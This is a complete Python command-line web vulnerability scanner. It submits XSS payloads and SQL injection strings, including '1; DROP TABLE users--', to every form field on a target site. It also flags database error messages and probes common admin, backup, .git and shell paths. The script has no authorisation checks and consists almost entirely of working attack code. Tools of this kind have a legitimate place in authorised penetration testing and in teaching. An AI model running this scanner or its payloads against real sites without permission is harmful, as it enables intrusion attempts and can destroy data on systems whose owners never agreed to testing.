#!/usr/bin/env python3
"""
Web Vulnerability Scanner
==========================
Scans a target website for common vulnerabilities:
  1. XSS (Cross-Site Scripting) — injects script payloads into forms
  2. SQL Injection — tests form inputs for SQL errors
  3. Directory Traversal — checks for sensitive exposed files
  4. Hidden directories / admin panels

Usage:
    python vuln_scanner.py -u http://target.com
    python vuln_scanner.py -u http://target.com --xss --sqli

Requirements:
    pip install requests bs4
"""

import requests
from bs4 import BeautifulSoup
import argparse
import urllib.parse
import sys


def get_arguments():
    parser = argparse.ArgumentParser(description="Web Vulnerability Scanner")
    parser.add_argument("-u", "--url", dest="url", required=True,
                        help="Target URL (e.g. http://target.com)")
    parser.add_argument("--xss",  action="store_true", help="Run XSS scan")
    parser.add_argument("--sqli", action="store_true", help="Run SQLi scan")
    parser.add_argument("--dirs", action="store_true", help="Run directory scan")
    parser.add_argument("--all",  action="store_true", help="Run all scans")
    return parser.parse_args()


# ── XSS Payloads ─────────────────────────────────────────
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert(1)>",
    "'\"><script>alert('XSS')</script>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert('XSS')>",
]

# ── SQLi Payloads ─────────────────────────────────────────
SQLI_PAYLOADS = [
    "'",
    "' OR '1'='1",
    "' OR 1=1--",
    "\" OR \"\"=\"",
    "1' ORDER BY 1--",
    "1; DROP TABLE users--",
]

SQLI_ERRORS = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "sqlstate",
    "syntax error",
    "microsoft ole db provider",
]

# ── Common directories to check ───────────────────────────
COMMON_DIRS = [
    "admin", "administrator", "login", "wp-admin", "phpmyadmin",
    "dashboard", "panel", "backup", "uploads", "files",
    "config", "test", "dev", "api", "robots.txt", ".git",
    "shell", "cmd", "console", "manager",
]


def get_all_forms(url):
    """Scrape all HTML forms from a page."""
    try:
        response = requests.get(url, timeout=10)
        soup = BeautifulSoup(response.content, "html.parser")
        return soup.find_all("form")
    except requests.RequestException as e:
        print(f"[!] Error fetching {url}: {e}")
        return []


def get_form_details(form):
    """Extract action URL, method, and all input fields from a form."""
    details = {}
    action = form.attrs.get("action", "")
    method = form.attrs.get("method", "get").lower()

    inputs = []
    for input_tag in form.find_all("input"):
        input_type  = input_tag.attrs.get("type", "text")
        input_name  = input_tag.attrs.get("name")
        input_value = input_tag.attrs.get("value", "")
        inputs.append({"type": input_type, "name": input_name, "value": input_value})

    details["action"] = action
    details["method"] = method
    details["inputs"] = inputs
    return details


def submit_form(form_details, url, payload):
    """Submit a form with a given payload in all text fields."""
    target_url = urllib.parse.urljoin(url, form_details["action"])
    data = {}

    for input_field in form_details["inputs"]:
        if input_field["type"] in ("text", "search", "email", "password", ""):
            data[input_field["name"]] = payload
        else:
            data[input_field["name"]] = input_field["value"]

    try:
        if form_details["method"] == "post":
            return requests.post(target_url, data=data, timeout=10)
        else:
            return requests.get(target_url, params=data, timeout=10)
    except requests.RequestException:
        return None


# ══ XSS Scanner ══════════════════════════════════════════
def scan_xss(url):
    print(f"\n[XSS] Scanning: {url}")
    forms = get_all_forms(url)
    print(f"[XSS] Found {len(forms)} form(s)")
    found = False

    for form in forms:
        details = get_form_details(form)
        for payload in XSS_PAYLOADS:
            response = submit_form(details, url, payload)
            if response and payload in response.text:
                print(f"\n[!] XSS VULNERABILITY FOUND!")
                print(f"    URL:     {url}")
                print(f"    Payload: {payload}")
                found = True

    if not found:
        print("[XSS] No XSS vulnerabilities detected")


# ══ SQLi Scanner ══════════════════════════════════════════
def scan_sqli(url):
    print(f"\n[SQLi] Scanning: {url}")
    forms = get_all_forms(url)
    print(f"[SQLi] Found {len(forms)} form(s)")
    found = False

    for form in forms:
        details = get_form_details(form)
        for payload in SQLI_PAYLOADS:
            response = submit_form(details, url, payload)
            if response:
                for error in SQLI_ERRORS:
                    if error in response.text.lower():
                        print(f"\n[!] SQL INJECTION VULNERABILITY FOUND!")
                        print(f"    URL:     {url}")
                        print(f"    Payload: {payload}")
                        print(f"    Error:   {error}")
                        found = True
                        break

    if not found:
        print("[SQLi] No SQL Injection vulnerabilities detected")


# ══ Directory Scanner ══════════════════════════════════════
def scan_directories(url):
    print(f"\n[DIRS] Scanning directories on: {url}")
    found_count = 0

    for directory in COMMON_DIRS:
        target = urllib.parse.urljoin(url, directory)
        try:
            response = requests.get(target, timeout=5)
            if response.status_code == 200:
                print(f"[+] FOUND [{response.status_code}]: {target}")
                found_count += 1
            elif response.status_code == 403:
                print(f"[~] FORBIDDEN [{response.status_code}]: {target}")
        except requests.RequestException:
            pass

    print(f"[DIRS] Scan complete — {found_count} item(s) found")


def main():
    args = get_arguments()
    url = args.url

    if not url.startswith("http"):
        url = "http://" + url

    print(f"\n{'='*55}")
    print(f"  Web Vulnerability Scanner")
    print(f"  Target: {url}")
    print(f"{'='*55}")

    if args.all or args.xss:
        scan_xss(url)
    if args.all or args.sqli:
        scan_sqli(url)
    if args.all or args.dirs:
        scan_directories(url)

    if not any([args.xss, args.sqli, args.dirs, args.all]):
        print("\n[*] No scan type selected. Use --xss, --sqli, --dirs or --all")
        print("    Example: python vuln_scanner.py -u http://target.com --all")


if __name__ == "__main__":
    main()
